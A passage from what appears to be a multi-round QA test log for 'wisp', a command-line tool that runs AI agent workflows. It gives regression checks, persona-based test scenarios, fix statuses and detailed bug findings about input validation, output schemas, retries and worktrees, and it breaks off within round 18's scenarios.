     all=[{"matrix":{},"output":null,"state":"skipped"}]`.
   - Expected: `[]` (zero runs), so a step that reports or counts results sees none. Code: the skipped foreach node's
     report in `plugins/workflows/core/src/lib.rs` (the list a fan-out step's `output` is built from).
6. **bug, low–med**: an input declaration's own `default`/`type`/`options` aren't checked.
   - `f15/inp.yml`: `env: { type: choice, options: [staging, prod], default: qa }`, `n: { type: number, default: "three" }`,
     `kind: { type: choice }` → validate `✓`. `run inp … pr-number=7 kind=x` ran with `INP qa three 7`; typing `env=qa`
     is refused (`input env is one of staging, prod, not "qa"`). `kind` takes any value.
   - Expected: validate refuses `inputs.env.default: qa isn't one of its options (staging, prod)`, `inputs.n.default:
     "three" isn't a number`, `inputs.kind: type choice needs options`. Code: `check`
     (`plugins/workflows/core/src/lib.rs:47`) with `input_default`/`input_options`/`input_type` (lines 918–937).
7. **UX gap, low**: run status words that mislead.
   - `workflows status <run started from the CLI>` shows `held true` for the whole run (`to`, while `slow` was running and
     retrying): it means "the owner is a task made for this run" (`run.rs:167`), but reads as paused; a step's `held`
     means waiting to start.
   - The step id `ls` lists first (`rr · b  step of 01a2322fd1b9…`) given to `workflows status` / `workflows edit` →
     `no workflow run 01a2322fd2d2…`, exit 4; it could say `b is a step of run 01a2322fd1b9…: wisp workflows edit
     01a2322fd1b9… --retry b`.
   - A step that failed its output schema lists as `review` in `ls` (`rr · b`), and `ls --state error` shows only its run.
   - Expected: drop `held` from the CLI view (or name it `owner: made for this run`), map a step id to its run, list a
     failed step as `error`. Code: `view` (`plugins/workflows/host/src/run.rs:274`), the edit/status lookup in
     `plugins/workflows/host/src/lib.rs`.
8. **missing feature, low**: no way to pass a file's contents as an input.
   - `x run body --formula f15/body.yml issue=@issue.txt --wait` → the agent got `BODY: @issue.txt`. (`"issue=$(cat
     issue.txt)"` works in a shell, but not for a file a trigger or a teammate names.)
   - Expected: `k=@file` reads the file (as `gh workflow run -F k=@file` / `curl -d @file`), `k=@-` stdin; a literal `@`
     as `k=@@…`. Code: the `k=v` parsing for workflow inputs in `crates/wisp/src/commands.rs` (`recipe_run` / the
     workflow launch).

## Round 16 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 6cebf68f, copied to `/tmp/wf16/bin/wisp`, port 4964, `HOME=/tmp/wf16/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE=/tmp/wf16/block.json`
(rewritten before each run), `FAKE_GATE=/tmp/wf16/gate`. Repo `/tmp/wf16/repo` (round 15's `.wisp/wisp.yml`, applied),
formulas in `/tmp/wf16/f/*.yml`. The user's MCP is `wisp mcp` (`/tmp/wf16/mcp.py`); the lead agent's calls go to `/api/mcp`
with a gated task's headers (`/tmp/wf16/hmcp.py`, token read by `/tmp/wf16/lead.py` while the turn runs). `x` = the wrapper
plus `[exit=N]`.

### Regression check

| Earlier finding | Now |
|---|---|
| R15 #1 `run "<prompt>"` with a valued flag | holds: `run "zq13 two words" --wait --timeout 30` → stdin ends `zq13 two words`; `--factory fc --wait` → `Task: zq22 two words` |
| R15 #2 nested output schemas | holds: `its output needs files[0].path, meta.count`; validate names `meta.langg` (`its schema says count, lang`) |
| R15 #3 matrix `exclude:` | holds: claude/low, claude/high, codex/low only |
| R15 #4 structured outputs to the lead / `wisp_wait` | holds: `- b [done] ok: true · verdict: APPROVE`; the lead's end message has each step's fields (arrays as `files: 2 items`) |
| R15 #5 empty foreach | holds: `FE0AFTER all=[]` |
| R15 #6 input declarations | holds: the three slips refused by validate |
| R15 #8 `issue=@file` | holds: the agent got the file's text |
| Spot checks R7 #6 (auto `retries:` says the last failure), R12 (`--timeout 2` → 124 with and without `--json`), R14 #7 (`workflows status tiny`), R14 #7b (`onf can't run: … gpt5x`) | hold |

Still open and seen again (not re-reported): R15 #7 (`held true` in `--json`/status, failed-schema steps list as `review`),
R13 #4 (`--change` on a failed step; the lead's failure message still suggests "change its prompt first with change"), R13 #8
(`rerun <run> who=bob` → bare usage), R12 #4 (`show <task>` → `(output: update wisp to see this)`, also on a plain
`run "…" --wait`), R5 #11 (`workflows edit` prints `ok true` / `workflows_status says …` in the CLI).

### Scenarios

| # | Scenario (persona → steps) | Result |
|---|---|---|
| 1 | Release engineer: `rel` with `version` (required), `dry: { type: boolean }`, `targets: { type: list, default: [npm, brew] }` foreach'd; `run rel version=1.2 [dry=true] [targets=…] --wait` | defaults, `dry=true` skip, `dry=yes` refusal PASS. **FAIL**: `type: list`/`type: int` pass validate; `targets=npm,brew,docker` fails at `pub` after `bump` ran; with `type: array` every natural form is refused as `is a array` with no hint (finding 2) |
| 2 | Command-line slips: `run gin --pr 7`, `pr 7`, `pr:7`, `n=x`, `PR=7`, `prr=8`, `gn pr=7`, `pr=` | refusals PASS (`takes name=value inputs, not "pr 7"`, `n is a number`, `has no input prr`). **GAP**: `gn` has no did-you-mean, `PR=7` says `needs pr=…` (finding 8); **FAIL**: `pr=` runs with an empty required input (finding 4) |
| 3 | Typo with `--formula`: `run bdy --formula f/body.yml`, `run gn pr=3 --formula f/gin.yml`, `run gin --formula f/body.yml` | **FAIL**: each starts a paid agent task whose prompt is the typo (finding 1) |
| 4 | Change and re-apply: gate `tiny.a`, start a run, add step `c` + rename `newer`→`newest`, `plan`, `apply`, release | PASS: the run in flight keeps its spec (`TINYB got`, no `c`); plan shows the diff and `--prune` for `newer` |
| 5 | YAML slips: `needs: a`, a cycle, reading a step not needed, `retries: -1`, foreach+matrix, `tasks.a.result`, `input.who`, `agent: Claude`, `continue-on-error`, `tasks:` as a list, no `wisp: 1` | PASS (each refused with the field and the fix) |
| 6 | Strict output contract: `output: { require: [verdict], properties: { verdict: { pattern }, files: { minItems: 1 }, title: { maxLength: 5 } }, additionalProperties: false }` | **FAIL**: validate ✓, the run is `done`, the next step got an empty `verdict` (finding 3) |
| 7 | Fan-out review where items fail: `rev` (`foreach`, `optional: true`, `enum: [ok, bad]`) answers `maybe`; `sum` reads `tasks.rev.output[0].output.verdict` | **FAIL**: `sum` got `first=maybe`, the value that failed the schema (finding 5) |
| 8 | Lead agent fixes and retries: inline spec `a → b (output ok) → c`; `b` fails; fix the answer; `workflows_edit retry b` from a later turn | PASS: second end message `b [done] ok: true`, `L2C ok=true`. **GAP**: the retry prompt has no word of the failure, and the failure says the hero's fields were the output (finding 6) |
| 9 | User in their harness over `wisp mcp`: `workflows_run` with missing/typed/unknown inputs, `gn`, `"9"` for a number, `""` for a required input, then `workflows_status` | typed/unknown/missing PASS; `"9"` is compared as a number; **FAIL**: `{"pr": ""}` starts the run (finding 4), `gn` has no hint (finding 8) |
| 10 | Script fans out two runs and waits: `run gin pr=1 -d`, `run gin pr=2 -d`, `wait A B`, `ls --workflow gin --state done` | **GAP**: `wait takes one task` (finding 7); `--state done` lists nothing (ended runs are `review`, cf. R15 #7) |
| 11 | Long run: `stop <run>`, `wait`, `rerun <run> --wait` (a `--formula` run), `workflows edit --retry b` on a stopped run; `run tg --wait --timeout 2 --json` | PASS: `✗ b stopped`, `– c the run was stopped`, exit 1; rerun all done; timeout 124 |
| 12 | Values in prompts: `inputs` with `${{ … }}` and quotes; an output with an object, `0.5`, `false`, `null`, `tasks.p.state` | PASS: literal `${{ inputs.n }}`, quotes kept, `meta={"a":1,…} score=0.5 ok=false note= state=done` |

### Status (fix/wf-r17)

| Finding | Status |
|---|---|
| 1 a name typo with `--formula` starts a task | fixed: refused, listing what the file declares |
| 2 list inputs (`a,b`), unknown input types | fixed: `a,b` is the list for `type: array`; `validate` refuses types it doesn't read |
| 3 schema keywords wisp doesn't check | fixed: `validate` says so (`require`, `pattern`, `minItems`…) |
| 4 an empty value passes a required input | fixed |
| 5 a step's refused output passed on | fixed: none |
| 6 a manual retry doesn't say why | fixed: the retry's prompt says what the last try didn't do |
| 8 `PR=7` told it needs `pr=` | fixed: the unknown input is said first |
| 7, 9, rest of 8 | open (`wait A B`; a "did you mean" for short names; quoted text after stop/wait is a prompt by design) |

### Findings (round 16)

1. **bug, med**: `wisp run <name> [k=v…] --formula F` with a name F doesn't declare starts an agent task with the typed words
   as its prompt.
   - `x run bdy --formula ../f/body.yml` → `◌ started 01a2323ebe2b… under ../f/body.yml`, the agent's prompt ends `bdy`;
     `x run gn pr=3 --formula ../f/gin.yml` → a task `gn pr=3`; `x run gin --formula ../f/body.yml` → a task `gin`. All
     exit 0. Without `--formula`, `x run gn pr=7` is refused (`no declared task, recipe or workflow named gn`, exit 2).
   - Expected: an unquoted word list (one word, or words with `k=v`) that names nothing in F is refused: `../f/body.yml
     declares no task or workflow named bdy (it declares: body); a prompt goes in quotes`. Code: the `else` branch in
     `crates/wisp/src/tasks_cli.rs:435` (`let prompt = all.join(" ")`) that makes any unmatched words a prompt.
2. **bug, med**: list inputs can't be declared or typed in a way that works.
   - `targets: { type: list, default: [npm, brew] }` and `{ type: int }` pass `validate` (any type word is taken; nothing
     is checked). `run rel --formula f/rel.yml version=1.2 targets=npm,brew,docker --wait` → `✓ bump`, then `✗ pub foreach:
     ${{ inputs.targets }} gave a text, not a list`, exit 1: the release step already ran.
   - With `type: array` the run is refused up front, but every natural form is: `targets=npm,brew`, `targets=npm`,
     `'targets=[npm, brew]'` → `rel: input targets is a array, not "npm,brew"`. Only JSON (`'targets=["npm","brew"]'`)
     works, and nothing says so.
   - Expected: validate refuses an unknown input type (`inputs.targets: type list isn't one: string, number, boolean,
     choice, array`); an `array` input takes `a,b` (or YAML flow `[a, b]`), and its refusal shows the form
     (`targets is a list: targets=npm,brew or targets='["npm","brew"]'`). Code: the declaration checks in `check`
     (`plugins/workflows/core/src/lib.rs:247`), the value check in `check_inputs` (`plugins/workflows/host/src/run.rs:~820`).
3. **bug, low–med**: an `output` schema's other JSON Schema words are silently ignored, typos included.
   - `f/sc.yml`: `output: { type: object, require: [verdict], properties: { verdict: { type: string, pattern:
     "^(APPROVE|REJECT)$" }, files: { type: array, minItems: 1 }, title: { type: string, maxLength: 5 } },
     additionalProperties: false }`; the agent gave `{"files":[],"title":"a very long title","extra":1}` → validate ✓,
     `✓ a`, `✓ b`, `done`, exit 0; `b`'s prompt was `SCB ` (empty verdict).
   - Expected: either check them (`pattern`, `minItems`/`maxItems`, `minLength`/`maxLength`, `additionalProperties`), or
     validate refuses a word it doesn't check (`tasks.a.output: require isn't checked (did you mean required?)`). Code:
     `schema_problems` (`plugins/workflows/core/src/lib.rs:151`, `WORDS`) and the output check beside it.
4. **bug, low–med**: an empty value passes a required input.
   - `x run gin pr= --wait` → done, the agent got `GIN  3`; MCP `workflows_run {name: gin, inputs: {pr: ""}}` → started.
     (`{pr: null}` is refused: `gin needs pr=…`.)
   - Expected: `gin needs pr=…` for `""` too (GitHub refuses an empty required input). Code: `missing` in
     `check_inputs` (`plugins/workflows/host/src/run.rs:~800`).
5. **bug, low–med**: a step that failed its output schema still hands that output on.
   - `f/fp.yml`: `rev` (`foreach`, `optional: true`, `verdict: { enum: [ok, bad] }`) answered `maybe` → `✗ rev[1] its output
     needs verdict as one of ok, bad`; `sum` got `FPSUM first=maybe`, and `tasks.rev.output` lists the failed runs with
     their full invalid output (`"state":"failed"` beside it).
   - Expected: a failed run's `output` is `null` (its answer stays on its task), so a later step never reads a value
     the schema refused. Code: the run list a step's `output` is built from (`plugins/workflows/core/src/lib.rs:481–491`).
6. **UX gap, low–med**: a manual retry doesn't say what went wrong, and the failure misnames the output.
   - Lead: `b` (`required: [ok]`) failed; `workflows_edit {retry: [b]}` → `b`'s second prompt is word for word the first.
     An automatic retry (`retries: 1`) adds `(Your last try didn't do: …)`; `--retry` from the CLI or MCP doesn't.
   - With no output block the failure reads `its output needs ok (it gave {"status":"done","summary":"No question
     asked.","title":"Fake claude finished"})`: the hero's fields, as if the agent's output block had them.
   - Expected: `--retry` carries the last why like `retries:`; `(it gave no output block)` when there was none. Code:
     the retry path in `plugins/workflows/host/src/lib.rs` (edit) vs the attempt loop's note; the why's `it gave` in
     `plugins/workflows/core/src/lib.rs` (`output_of`, line ~831).
7. **missing feature, low**: `wisp wait` takes one run.
   - `x wait 01a2323c8d5a… 01a2323c8d91…` → `wisp wait takes one task, not …: wisp wait <task>`, exit 2. `wisp stop` takes
     several; a script that starts N runs `-d` has to loop, and can't say "wait for all, exit 1 if any failed".
   - Expected: `wait A B …` waits for all (exit: worst of them; `--json` an array), or `--any`. Code:
     `crates/wisp/src/commands.rs:138`.
8. **UX gap, low**: input and workflow typos get no hint.
   - `x run gn pr=7` → `no declared task, recipe or workflow named gn: …` (no `did you mean gin?`); MCP `workflows_run
     {name: gn}` the same. `x run gin PR=7` → `gin needs pr=…` (the missing check runs before the unknown one, so `PR`
     isn't named); `prr=8` → `gin has no input prr: it takes n=… pr=…`.
   - Expected: `did you mean gin?` (the close-name helper is in `words.rs`), and `gin has no input PR: did you mean pr?`
     before `needs`. Code: `run_miss` (`crates/wisp/src/words.rs:1137`), `check_inputs` order (`run.rs:851–862`).
9. **UX gap, low (may be by design, r22/r37)**: `wisp stop|wait "<text that isn't an id>"` starts an agent task.
   - `x stop "no such run"` → `◌ launched: stop no such run`; `x wait "Error: x"` → `◌ launched: wait Error: x`. A script
     doing `wisp wait "$(wisp … | grep …)"` that got an error line instead of an id launches a paid run (`x stop ""` is
     refused).
   - Expected: for `stop`/`wait`/`rerun`, one argument that isn't an id is refused (`no task "no such run"; a prompt
     that starts with stop: wisp -- stop …`). Code: the verb routing in `crates/wisp/src/cli.rs`/`words.rs`.

## Round 17 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 1b65f731, copied to `/tmp/wf17/bin/wisp`, port 4963, `HOME=/tmp/wf17/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE=/tmp/wf17/block.json`
(rewritten before each run), `FAKE_GATE=/tmp/wf17/gate`. Repo `/tmp/wf17/repo` (round 16's `.wisp/wisp.yml` plus `li`,
applied), formulas in `/tmp/wf17/f/*.yml`. User MCP: `/tmp/wf17/mcp.py` (`wisp mcp`); lead agent MCP: `/tmp/wf17/hmcp.py`
with a gated task's headers. `x` = the wrapper (cwd `/tmp/wf17/repo`) plus `[exit=N]`.

### Regression check

| Earlier finding | Now |
|---|---|
| R16 #1 a name typo with `--formula` | holds: `run bdy --formula f/body.yml` → `declares no task or workflow named bdy (did you mean body?)`, exit 2; `gn pr=3` the same |
| R16 #2 list inputs, unknown types | holds: `files=a.ts,b.ts` → `LIEACH a.ts`, `LIEACH b.ts`; `type: list` / `type: int` refused by validate |
| R16 #3 schema keywords wisp doesn't check | holds: `additionalProperties`, `require`, `pattern`, `minItems` each refused, with what wisp checks |
| R16 #4 an empty required input | holds: `run gin pr=` → `gin needs pr=…`, exit 1 |
| R16 #5 a refused output passed on | holds: `FPSUM first=` and each failed run's `"output":null` |
| R16 #6 manual retry says why | holds: `workflows edit <run> --retry b` → the prompt ends `(Your last try didn't do: try 1 failed: its output needs ok …)`; `c` got `ok=true` |
| R16 #8 `PR=7` | holds: `gin has no input PR: it takes n=… pr=… tag=…` |
| Spot checks R15 #3 (matrix `exclude:`), R12 (`--timeout 2` → 124), R14 #7 (`workflows status rr` hint) | hold |

Still open and seen again (not re-reported): R16 #6's second half (no output block still reads `it gave {"status":"done",
"summary":…,"title":…}`), R16 #7 (`wait A B`), R16 #8's did-you-mean for `gin has no input PR`, R15 #7 (`held true`; `ls
--workflow` lists every step before its run), R5 #11 (`workflows edit` prints `ok true` / `workflows_status says …`).

### Scenarios

| # | Scenario (persona → steps) | Result |
|---|---|---|
| 1 | YAML slips a newcomer makes: `timeout: 30s`, `timeout: 0.5`, `timeout-minutes: 10`, `output: { verdict: string }`, `inputs: { pr: number }`, `foreach:`/`if:` without `${{ }}`, `matrix: { agent: claude }`, `agent: gpt-5`, duplicate step key, `inputs.who` undeclared, `model: opus-9, effort: ultra`, `mode: yolo`, `${{` unclosed, a tab, `prompt: Fix: the bug`, reading a step not needed | most PASS (each refused with the field; bare `foreach`/`if` work). **GAP**: `effort: ultra`/`model: opus-9` pass validate and reach the harness's argv (finding 5); `pr: number` is a default of the text `number` (finding 6); `30s` / `timeout-minutes` / duplicate-key messages mislead (finding 8) |
| 2 | Deployer on the CLI: `li` with `files: array`, `env: choice [staging, prod]`, `dry: boolean`; `env=prd`, `dry`, `--dry`, `files=a.ts,`, `'files=a b.ts,c.ts'`, `dry=false` | PASS: `is one of staging, prod, not "prd"`, `takes name=value inputs, not "dry"`, trailing comma dropped, `ship` runs on `dry=false` |
| 3 | User in their harness over `wisp mcp`: `workflows_run li` with `files` as a list, as `"c.ts,d.ts"`, `dry: "false"`, `dry: "no"`, `env: "prd"`, `lii`, mixed list | refusals PASS. **FAIL**: `dry: "false"` is accepted but kept as text, so `if: ${{ inputs.dry == false }}` skips `ship` (finding 2) |
| 4 | Lead agent over `/api/mcp`: inline spec with `timeout_minutes` (refused, lists fields), a gated two-step spec, `workflows_status {id: "lx"}`, `workflows_stop` | PASS (`stopped`, `ok: true`); `status` by name: see finding 7 |
| 5 | Multi-turn step: `a: { prompt, steps: ["MPA second"], output: { required: [ok] } }`; the first turn gives the block, the last doesn't | **FAIL**: `✗ a its output needs ok`, the run fails (finding 1) |
| 6 | Cost guard: `budget: { usd: 0.015 }` over a → b → c; `concurrency: 1` over a 3-agent matrix | PASS: `– c the run's budget ($0.015) is spent`, exit 1; one agent at a time |
| 7 | Fix in isolation then check: `fix: { worktree: true }` → `check` (needs fix) | **GAP**: `check` runs in the repo, not `fix`'s worktree, and never sees its edits; the run's end doesn't say where they are (finding 4) |
| 8 | Hung step: `timeout: 1, retries: 1` on a gated step | PASS: 2 tries, 2 min, `✗ a it ran past its timeout`, `– b a task it needs failed`, exit 1 |
| 9 | Factories with `--wait`: `fc` (checks exit 3), `gfac` (review approves), `--factory fcc` | PASS: exit 1 with `Checks still fail after 2 rounds`, exit 0 `✓ build · ✓ review`, `no factory named fcc: … fc, gfac` |
| 10 | Change and re-apply: rename `gin`'s input `pr` → `pull`, `plan`, `apply`, `rerun <old run>`, `rerun --from latest` | PASS: rerun as it ran (`GIN 4 3`), `--from latest` says to `run gin` instead, `run gin pr=4` names `pull` |
| 11 | Script: `run rr -d --json` → id, `wait <id> --json` | PASS: `{"id","state":"running","workflow"}`; wait exit 1, each step's state and why |
| 12 | Two runs of `long` going; `workflows stop long`, `stop long`, `stop A B` | **GAP**: `no workflow run long is going` while two are (finding 7); `stop A B` PASS |
| 13 | Inputs from files: `files=@files.txt` (two lines) for a list, `issue=@nope.txt`, `pull=@nope.txt` | **FAIL**: a missing file starts the run with the text `@nope.txt`; a file for a list is one item (finding 3) |

### Status (fix/wf-r18)

| Finding | Status |
|---|---|
| 1 `steps:` + `output:` asked on the first turn, judged on the last | fixed: asked on the last turn |
| 2 MCP `"false"` for a boolean input stays text | fixed: declared booleans and numbers are converted |
| 3 `k=@missing.txt` starts a run with the literal text; a file to an array is one item | fixed: refused before the run; a file's lines are list items |
| 5 `effort: ultra` passes validate | fixed (a model name can't be checked offline) |
| 6 `pr: number` is a default of the text "number" | fixed: validate says how to write a type |
| 4, 7, 8 | open (worktree step changes for later steps; stop/status by workflow name; YAML message wording) |

### Findings (round 17)

1. **bug, medium**: a step with `steps:` and `output:` is asked for its output on its first turn but judged on its last.
   - `f/mp.yml`: `a: { prompt: "MPA first", steps: ["gate mp2 MPA second"], output: { required: [ok], … } }`. The first
     turn's prompt ends `End your answer with this wisp block …`; it gave `{"ok":true}`. The second turn's prompt is
     `MPA second` alone (no ask); it gave no block → `✗ a its output needs ok (it gave {"status":"done",…})`, `– b a task it
     needs failed`, exit 1.
   - Expected: the ask goes on the turn the output is read from (the last prompt of `steps`), or the output is the last
     turn that gave an `output` block. Code: `with_output_ask` is applied to `prompt` only
     (`plugins/workflows/core/src/lib.rs:647`), `outcome` reads the last turn (`plugins/workflows/host/src/run.rs:474`).
2. **bug, medium**: over MCP a boolean input given as `"false"` is accepted but stays text, so `if:` on it goes the wrong way.
   - `workflows_run {name: li, inputs: {files: [a.ts, b.ts], dry: "false"}}` → started; `workflows_status` shows
     `"dry":"false"` and `ship skipped if: ${{ inputs.dry == false }} was false`. The CLI's `dry=false` runs `ship`
     (`"dry": false`). `dry: "no"` is refused (`is a boolean, not "no"`), so the check knows `"false"` is meant as false.
   - Expected: `"true"`/`"false"` become booleans for a `boolean` input (as the CLI does), like `"9"` for a number. Code:
     `check_inputs` accepts `Some("true" | "false")` without converting (`plugins/workflows/host/src/run.rs:838`); the CLI
     converts in `input_value` (`crates/wisp/src/tasks_cli.rs:772`).
3. **bug, low–medium**: `k=@file` with a file that isn't there runs with the text `@file`.
   - `x run body issue=@nope.txt --formula f/body.yml` → `◌ workflow body …`, exit 0; the agent got `BODY: @nope.txt`.
     `run gin pull=@nope.txt` and `run li files=@nope.txt` (`LIEACH @nope.txt`) the same: a typo in a file name starts a
     paid run on garbage.
   - Also: `files=@files.txt` (`x.ts\ny.ts`) for an `array` input is one item `x.ts\ny.ts` (`each[1]` only).
   - Expected: `no file nope.txt (for issue=@…; a value that starts with @: issue=@@…)`, exit 2, nothing started; a file
     for an array input is one item per line. Code: `input_value` falls through on `read_to_string` failing
     (`crates/wisp/src/tasks_cli.rs:766`).
4. **missing feature / UX gap, medium**: a later step can't see an earlier `worktree: true` step's changes.
   - `f/wt.yml`: `fix: { agent: codex, worktree: true }` → `check: { needs: [fix] }`. `fix` wrote `notes.txt` in
     `~/.wisp/worktrees/repo-01a23247a3c9…` (branch `wisp/wt-fix-…`); `check` ran in `/tmp/wf17/repo`, which has no
     `notes.txt`. The run ends `✓ fix ✓ check done`, with no word of the branch or folder `fix`'s work is in.
   - Expected: a way to run a step in an earlier step's worktree (`worktree: fix`, or `project: ${{ tasks.fix.worktree }}`),
     or steps that need a worktree step run in it by default; the end lines name the branch. Code: `worktree` is passed
     per step only (`plugins/workflows/host/src/run.rs:198`); the expression scope has no step folder
     (`plugins/workflows/core/src/lib.rs`).
5. **UX gap, low–medium**: `validate` doesn't check a step's `effort` (or `model`), though `wisp run --effort` does.
   - `f/y12.yml`: `a: { agent: claude, effort: ultra, model: opus-9 }` → `✓ 1 resource`; the run passes `ultra` and
     `opus-9` to the harness's argv. `x run --effort ultra "hello effort"` → `--effort takes minimal, low, medium, high,
     xhigh or max, not ultra. Nothing was launched`. `mode: yolo` is refused by validate.
   - Expected: validate refuses a literal effort outside the list (as for `mode`, skipping `${{ }}` values); a model the
     harness's catalogue doesn't list at least a warning. Code: `check` (`plugins/workflows/core/src/lib.rs:65`, beside
     the mode check).
6. **UX gap, low–medium**: `inputs: { pr: number }` is a default of the text `number`.
   - `f/y4.yml`: `inputs: { pr: number, env: { type: choice, … } }` validates; `run s env=prod` → the agent got
     `Y4 number prod`. The shorthand `name: value` is a default (`who: world`), so a type written as the shorthand is
     silently a value.
   - Expected: validate warns when a shorthand default is a type's name (`string`, `number`, `integer`, `boolean`,
     `array`, `object`, `choice`): `inputs.pr: "number" is its default; for a type: pr: { type: number }`. Code: the input
     declaration check in `plugins/workflows/core/src/lib.rs` (R15 #6's).
7. **UX gap, low–medium**: stopping or looking up a run by its workflow's name says there is none.
   - Two `long` runs going (`ls --workflow long --state running` lists both) → `x workflows stop long` → `✗ no workflow
     run long is going`, exit 4. `x stop long` → bare usage. `workflows status mp` for a `--formula` run → `no workflow
     run mp (no task mp)` (the saved-workflow hint `rr is a workflow's name; its runs are tasks …` is missing); the lead's
     `workflows_status {id: "lx"}` → `no workflow run lx`.
   - Expected: `long is a workflow; 2 runs going: <id>, <id> (wisp workflows stop <id>, or wisp stop <id> <id>)`, the same
     hint for formula and inline runs (match the run task's `workflow` field). Code: `plugins/workflows/host/src/run.rs:1055`
     and the status lookup that gives R14 #7's hint.
8. **UX gap, low**: three YAML messages lead the wrong way.
   - `timeout: 30s` → `should be integer or null, not "30s"` (twice, the second serde's `expected u64`): nothing says the
     unit is minutes, so `30` gives 30 minutes. `timeout-minutes: 10` → unknown field, no `did you mean timeout (minutes)?`.
     A duplicate step key → `duplicate mapping key: a, set DuplicateKeyPolicy in Options if acceptable` (a parser option
     the user can't set).
   - Expected: `timeout is in minutes (30s: write 1)`; a did-you-mean for `timeout-minutes`; `tasks.a is declared twice
     (line 8)`. Code: the schema error mapping in the wisp.yml loader (`crates/wisp` resources/validate), and the YAML
     error text.

## Round 18 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at daa136bd, copied to `/tmp/wf18/bin/wisp`, port 4962, `HOME=/tmp/wf18/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE=/tmp/wf18/block.json`
(rewritten before each run), `FAKE_GATE=/tmp/wf18/gate`. Repo `/tmp/wf18/repo` (round 17's `.wisp/wisp.yml`, applied),
formulas in `/tmp/wf18/f/*.yml` (earlier rounds') and `/tmp/wf18/g/*.yml` (new). User MCP: `/tmp/wf18/mcp.py`; lead agent
MCP: `/tmp/wf18/hmcp.py` with a gated task's headers. `x` = the wrapper (cwd `/tmp/wf18/repo`) plus `[exit=N]`.

### Regression check

| Earlier finding | Now |
|---|---|
| R17 #1 `steps:` + `output:` | holds: the ask is on `gate mp2 MPA second` (the last turn), `MPA first` has none; `✓ a ok: true`, `b` got `ok=true` |
| R17 #2 MCP `"false"` / `"7"` | holds for booleans: `dry: "false"` → `LISHIP prod`; `dry: "no"` refused. Numbers convert, but see finding 1 (`7.0`) |
| R17 #3 `@missing` / a file for a list | holds: `pull=@nope.txt` → `no file nope.txt`, exit 2 (with `--formula` too); `files=@files.txt` → `LIEACH a.ts`, `LIEACH b.ts` |
| R17 #5 `effort: ultra` | holds: `tasks.a.effort: ultra isn't one (minimal, …)` |
| R17 #6 `pr: number` | holds: `inputs.pr: number would be its default text; for a type, write pr: { type: number }` |
| Spot checks R16 #1 (`bdy --formula` did-you-mean), R16 #4 (`pull=`), R16 #8 (`PR=7`), R12 (`--timeout 2` → 124), R14 #7 (`workflows status rr`), R15 #7 (`gpt5x` refused before the run), R15 #9 (`stop` an ended run), R14 #3/#4 (`required: false`, `choice`) | hold |

Still open and seen again (not re-reported): R10 #5 (nothing in the CLI lists a workflow's inputs: `run gin --help` is the
generic help, `workflows list` names only), R13 #8 (`rerun <run> who=bob` → bare usage), R16 #8 (`run gni` has no did-you-mean),
R8 #7 (`contains(…)` → `',' isn't part of an expression`), R15 #7 (`ls --workflow` lists each step, a schema-failed step is
`review`), R16 #6's second half (no output block → `it gave {"status":"done",…}`).

### Scenarios

| # | Scenario (persona → steps) | Result |
|---|---|---|
| 1 | Release engineer with typed numbers: `num` (`n: integer` default 2, `ratio: number`, `pr: number` required), `if: ${{ inputs.n > 5 }}`; `pr=1234`, `n=7.5`, `n=8`, `n=0x10`; MCP `n: "7"`, `n: 7.5`, `n: "1e3"` | **FAIL**: every number typed as text reaches the prompt as a float (`pr=1234.0`, `NUMBIG 8.0`, `GIN 5 7.0`, `1000.0`); `n=7.5` passes `type: integer` (finding 1). `0x10` refused, `n == 3` still true |
| 2 | Fix and retry after the run ended: `rr` (`b` needs `ok`) fails; fix the answer; `workflows edit <run> --retry b`; `wait` | PASS: `b` and `c` run, `a` (expensive) not again, `RRC ok=true`, exit 0 |
| 3 | Plan → fan-out → fan-in: `plan` gives `files: [{path, lang}]`; `fix` foreach'd reads `item.path`/`item.lang`; `rev` a 2-agent matrix; `sum` reads `tasks.fix.output[0].item.path`, `tasks.rev.output[1].matrix.agent`, `tasks.plan.output.files[1].path` | `item.path`, matrix and nested reads PASS (`FOFIX a.ts in ts #0`, `revs=codex`, `all=b.py`); `.output.length` refused with a fix. **GAP**: `tasks.fix.output[0].item.path` passes validate and reads empty; the item is at `.matrix.item` (finding 2) |
| 4 | Change while it runs: `long` started (step `a` gated), edit `b`'s prompt, `plan`, `apply`, release `a` | **GAP**: plan/apply show the change and say nothing of the run going; `b` runs the old prompt `LONGB2` (finding 3) |
| 5 | Retire a workflow: delete `newest` from wisp.yml, `plan`, `apply`, `apply --prune`, `run newest` | PASS: plan `1 no longer declared here: --prune removes them`; `--prune` removes it; `run newest` refused |
| 6 | Factories from a script: `--factory gfac --wait --json`, `--factory fc --wait` | PASS: exit 0 / exit 1 with `Checks still fail after 2 rounds`; the JSON is the whole task (`ext["wisp.factory"].view.stations`) |
| 7 | Lead agent over `/api/mcp`: inline spec with `inputs: { n: integer, who: required }`, a foreach on `a`'s items; once without `who`, once with `n: "4"` | refusal PASS (`lin needs who=…`); the run starts, but the prompt gets `n=4.0` (finding 1) |
| 8 | Lint that may fail: `lint` `optional: true` with an output, `fix` `if: ${{ tasks.lint.state == 'failed' }}`, `ship` reads both states | PASS: `✗ lint`, `✓ fix`, `✓ ship`, `OPSHIP lint=failed fix=done clean=`, run `done`, exit 0 |
| 9 | Stop, look, rerun: `run tiny who=ann -d --json`, `stop <run>`, `wait <run> --json`, `rerun <run> -d --json`, `stop` again | PASS: `"state":"stopped"`, wait exit 1, rerun keeps `who=ann`, `nothing to stop … (error)` (wording: it was stopped) |
| 10 | Conditions a GitHub Actions user writes: `!inputs.dry && tasks.a.output.ok`, `inputs.dry \|\| inputs.n == 3`, `count >= 2`, `contains(…)`, `startsWith(…)` | operators PASS (`n=3` given still `== 3`); functions still open (R8 #7) |
| 11 | Nightly run of a workflow with a required input: trigger `t1 { on: schedule, workflow: tw }` where `tw` needs `pull`; a trigger with `inputs:` | **FAIL**: validate/apply accept `t1`; `trigger fire t1` → `failed: tw needs pull=…`, **exit 0**; `inputs:` on a trigger is an unknown field (findings 4, 5) |
